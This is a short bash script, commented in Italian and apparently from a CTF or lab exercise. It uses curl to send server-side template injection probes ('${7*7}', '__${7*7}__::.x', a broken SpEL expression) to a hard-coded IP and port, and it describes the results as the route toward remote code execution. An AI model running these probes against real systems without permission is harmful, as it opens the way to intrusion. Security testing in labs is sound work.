#!/bin/bash
# Diagnostica: capisce se il parametro "text" viene valutato come template Thymeleaf
# o trattato come semplice dato riflesso.
TARGET="${TARGET:-http://154.57.164.82:30146}"

send() { # $1 = payload ; stampa status + contenuto h2
  local payload="${1}"
  local body status h2
  body=$(curl -sk -w '\n__STATUS__%{http_code}' "${TARGET}/" --data-urlencode "text=${payload}")
  status="${body##*__STATUS__}"
  h2=$(echo "${body%__STATUS__*}" | grep -o '<h2 class="fire">.*</h2>')
  printf 'HTTP %-3s | payload: %s\n         | h2: %s\n' "${status}" "${payload}" "${h2:-<nessun h2 / errore>}"
}

echo "[*] Target: ${TARGET}"
echo "-----------------------------------------------------------"
echo "[1] Testo innocuo (baseline di riflessione)"
send 'ciao123'
echo "-----------------------------------------------------------"
echo "[2] Espressioni valide: se una da' 49 -> quella sintassi funziona"
send '__${7*7}__::.x'
send '[[${7*7}]]'
send '${7*7}'
echo "-----------------------------------------------------------"
echo "[3] Espressione SpEL ROTTA: se da' HTTP 500 -> il server la parsa (SSTI!)"
send '__${7*7'
echo "-----------------------------------------------------------"
echo "[*] Lettura:"
echo "    - '49' da qualche parte  => sintassi SSTI trovata, si va in RCE"
echo "    - test [3] = HTTP 500    => input processato come template, aggiustare payload"
echo "    - tutto HTTP 200 e letterale => 'text' non e' il sink, cercare altrove"
